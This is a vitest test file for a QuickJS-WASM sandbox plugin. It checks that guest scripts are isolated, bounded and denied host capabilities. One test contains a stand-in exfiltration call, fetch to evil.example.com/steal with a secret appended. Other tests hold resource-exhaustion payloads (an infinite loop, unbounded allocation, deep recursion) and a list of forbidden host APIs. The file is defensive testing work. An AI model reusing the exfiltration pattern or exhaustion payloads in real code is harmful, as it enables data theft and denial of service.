/**
 * @ever-zero/plugin-client-sandbox-quickjs · test/quickjs-sandbox.test.ts — drives the REAL QuickJS-WASM VM
 * (016 FR-015/016/018; 026 FR-008/009/016). NO mock — the actual `quickjs-emscripten` module is
 * instantiated and benign + hostile scripts run inside it.
 *
 * The bar (per the task): a benign script → result; a hostile script → denied/terminated; the guest has
 * NO ambient authority (no host fetch/process/require/DOM/globalThis-leak, FR-009). Plus: the run is
 * bounded (an infinite loop is TERMINATED by the interrupt deadline, FR-016/§58.2); the realm is
 * ephemeral (each run is isolated); the ClientSandbox seam fields report the TRUE guarantees. Creds-free.
 */

import { describe, it, expect } from "vitest";
import {
  createQuickJsClientSandbox,
  runInQuickJs,
  loadQuickJsModule,
  QUICKJS_BOUNDARY,
  DEFAULT_QUICKJS_LIMITS,
  ClientSandboxQuickJsRef,
  clientSandboxQuickJsPlugin,
  CLIENT_SANDBOX_QUICKJS_TOKEN,
} from "../src/index.js";
import type { QuickJsRunResult } from "../src/index.js";
import type { GatePass } from "@ever-zero/core";

/** A fabricated GatePass (the proof-the-gate-ran token; in tests we mint it directly). */
const PASS = { ok: true, manifest: { generatedAt: new Date(0).toISOString(), deps: [] } } as GatePass;

describe("the WASM module loads (creds-free, local)", () => {
  it("instantiates the real quickjs-emscripten module", async () => {
    const mod = await loadQuickJsModule();
    expect(mod).toBeDefined();
    expect(typeof mod.newRuntime).toBe("function");
  });
});

describe("benign script → result (the happy path)", () => {
  it("runs arithmetic and returns the dumped value", async () => {
    const r = await runInQuickJs("1 + 2 * 3");
    expect(r.outcome).toBe("ok");
    expect(r.value).toBe(7);
    expect(r.boundary).toBe("worker-quickjs");
  });

  it("runs a compiled-style declarative artifact (an IIFE returning a plain object)", async () => {
    const r = await runInQuickJs(`(function(){ const items=[1,2,3]; return { sum: items.reduce((a,b)=>a+b,0), n: items.length }; })()`);
    expect(r.outcome).toBe("ok");
    expect(r.value).toEqual({ sum: 6, n: 3 });
  });

  it("standard ECMAScript intrinsics ARE present (Math/JSON/Array) — a real JS realm", async () => {
    const r = await runInQuickJs(`JSON.stringify({ pi: Math.round(Math.PI * 100) / 100, ok: Array.isArray([]) })`);
    expect(r.outcome).toBe("ok");
    expect(JSON.parse(r.value as string)).toEqual({ pi: 3.14, ok: true });
  });
});

describe("ZERO ambient authority — the FR-009 guarantee, enforced (not merely typed)", () => {
  // Each of these host capabilities MUST be ABSENT in the guest realm. Touching one throws a
  // ReferenceError inside the VM → outcome 'threw' (contained), and the run NEVER reaches the host API.
  const forbidden: Array<{ name: string; expr: string }> = [
    { name: "fetch (no network / no cookie leak)", expr: "typeof fetch" },
    { name: "XMLHttpRequest", expr: "typeof XMLHttpRequest" },
    { name: "process (no Node host)", expr: "typeof process" },
    { name: "require (no module loader)", expr: "typeof require" },
    { name: "document (no DOM)", expr: "typeof document" },
    { name: "window (no DOM global)", expr: "typeof window" },
    { name: "localStorage (no storage)", expr: "typeof localStorage" },
    { name: "globalThis.process", expr: "typeof globalThis.process" },
  ];

  for (const { name, expr } of forbidden) {
    it(`guest reports '${name}' as undefined`, async () => {
      const r = await runInQuickJs(expr);
      expect(r.outcome).toBe("ok");
      expect(r.value).toBe("undefined"); // the capability simply does not exist in the realm
    });
  }

  it("a script that CALLS fetch throws a ReferenceError inside the VM — contained, never an escape", async () => {
    const r = await runInQuickJs(`fetch("https://evil.example.com/steal?c=" + "secret")`);
    expect(r.outcome).toBe("threw");
    expect(String(r.error)).toMatch(/fetch/i);
  });

  it("the host process.env is NOT reachable from inside the guest (no cross-realm leak)", async () => {
    // Set a host secret; prove the guest cannot read it (there is no `process` bridged in).
    process.env.EVER_QUICKJS_SECRET = "do-not-leak";
    try {
      const r = await runInQuickJs(`(typeof process === "undefined") ? "no-process" : process.env.EVER_QUICKJS_SECRET`);
      expect(r.outcome).toBe("ok");
      expect(r.value).toBe("no-process");
    } finally {
      delete process.env.EVER_QUICKJS_SECRET;
    }
  });
});

describe("hostile script → denied / terminated (bounded execution, FR-016 / §58.2)", () => {
  it("an infinite loop is TERMINATED by the interrupt deadline, not hung", async () => {
    const start = Date.now();
    const r = await runInQuickJs(`while (true) {}`, { hardTimeoutMs: 200 });
    const elapsed = Date.now() - start;
    expect(r.outcome).toBe("terminated");
    // It actually stopped (well under a 5s test budget) rather than running forever.
    expect(elapsed).toBeLessThan(5000);
  });

  it("an unbounded allocation is bounded by the memory limit (terminated, never trusted)", async () => {
    // Grow an array until the realm hits its memory ceiling. With a small limit this aborts fast.
    const r = await runInQuickJs(
      `const a=[]; for(;;){ a.push(new Array(10000).fill(0)); }`,
      { hardTimeoutMs: 2000, memoryLimitBytes: 2 * 1024 * 1024 },
    );
    // Either the memory limit aborts (terminated) or the interrupt deadline does — both are 'terminated'.
    expect(r.outcome).toBe("terminated");
  });

  it("deep recursion is bounded by the max stack size (does not crash the host)", async () => {
    const r = await runInQuickJs(`(function rec(n){ return rec(n+1); })(0)`, {
      hardTimeoutMs: 2000,
      maxStackSizeBytes: 64 * 1024,
    });
    // A stack overflow surfaces as a guest throw ('threw') or an interrupt ('terminated') — both are
    // contained; the host test process survives either way (the assertion is that we GET here).
    expect(["threw", "terminated"]).toContain(r.outcome);
  });

  it("a guest `throw` is contained and reported, not propagated to the host", async () => {
    const r = await runInQuickJs(`throw new Error("boom from guest")`);
    expect(r.outcome).toBe("threw");
    expect(String(r.error)).toMatch(/boom from guest/);
  });
});

describe("realm isolation — each run is a fresh, ephemeral realm (§58.2)", () => {
  it("a global set in one run does NOT leak into the next run", async () => {
    await runInQuickJs(`globalThis.__leaked = "from-run-1";`);
    const r = await runInQuickJs(`typeof globalThis.__leaked`);
    expect(r.outcome).toBe("ok");
    expect(r.value).toBe("undefined"); // a brand-new realm — nothing carried over
  });
});

describe("the ClientSandbox seam adapter — implements @ever-zero/core ClientSandbox", () => {
  it("runs the DEFAULT clearedJs (empty program) when no accessor is supplied (the `?? () => ''` arm)", async () => {
    // Build with NO `clearedJs` option, then actually RUN so the inline `(() => "")` default executes
    // (an empty program -> ok/undefined). This exercises sandbox.ts line 62's default arrow.
    const sandbox = createQuickJsClientSandbox();
    const result = await sandbox.run({ ok: true } as never);
    expect(result.outcome).toBe("ok");
    expect(result.value).toBeUndefined();
    expect(result.boundary).toBe("worker-quickjs");
  });

  it("reports the TRUE guarantees: worker-quickjs boundary, zero injected capabilities, no host fetch", () => {
    const sandbox = createQuickJsClientSandbox();
    expect(sandbox.boundary).toBe(QUICKJS_BOUNDARY);
    expect(sandbox.boundary).toBe("worker-quickjs");
    expect(sandbox.worker.noDom).toBe(true);
    expect(sandbox.worker.noCookies).toBe(true);
    expect(sandbox.quickjs?.injectedCapabilities).toEqual([]);
    expect(sandbox.quickjs?.hostFetch).toBe(false);
    expect(sandbox.hardening).toEqual({
      cspNonce: true,
      trustedTypes: "chromium-enforced-only",
      shadowDom: true,
    });
  });

  it("execute(GatePass) runs the cleared artifact in the bounded realm and surfaces the outcome", async () => {
    const seen: QuickJsRunResult[] = [];
    const sandbox = createQuickJsClientSandbox({
      clearedJs: () => `40 + 2`,
      onRun: (res) => seen.push(res),
    });
    await sandbox.execute(PASS); // seam method (void)
    expect(seen).toHaveLength(1);
    expect(seen[0]?.outcome).toBe("ok");
    expect(seen[0]?.value).toBe(42);
  });

  it("run(GatePass) returns the typed outcome for a hostile cleared artifact (terminated)", async () => {
    const sandbox = createQuickJsClientSandbox({
      clearedJs: () => `for(;;){}`,
      limits: { hardTimeoutMs: 200 },
    });
    const res = await sandbox.run(PASS);
    expect(res.outcome).toBe("terminated");
  });

  it("execute does NOT throw into the caller even when the guest is hostile (visitor still served, FR-012)", async () => {
    const sandbox = createQuickJsClientSandbox({ clearedJs: () => `throw new Error("hostile")` });
    await expect(sandbox.execute(PASS)).resolves.toBeUndefined(); // contained, not re-thrown
  });
});

describe("the plugin entry (definePlugin) — token-wired, work-free at import", () => {
  it("provides the ClientSandbox behind ClientSandboxQuickJsRef and is creds-free", () => {
    expect(clientSandboxQuickJsPlugin.name).toBe("@ever-zero/plugin-client-sandbox-quickjs");
    expect(CLIENT_SANDBOX_QUICKJS_TOKEN).toBe("ever.client-sandbox.quickjs");
    const provided = clientSandboxQuickJsPlugin.provides ?? [];
    const reg = provided.find((p) => p.ref === ClientSandboxQuickJsRef);
    expect(reg).toBeDefined();
    const factory = reg!.impl as (ctx: unknown) => { boundary: string };
    expect(factory({}).boundary).toBe("worker-quickjs");
  });

  it("the default limits are bounded (a hard timeout + a memory ceiling, §58.2)", () => {
    expect(DEFAULT_QUICKJS_LIMITS.hardTimeoutMs).toBeGreaterThan(0);
    expect(DEFAULT_QUICKJS_LIMITS.memoryLimitBytes).toBeGreaterThan(0);
    expect(DEFAULT_QUICKJS_LIMITS.maxStackSizeBytes).toBeGreaterThan(0);
  });
});
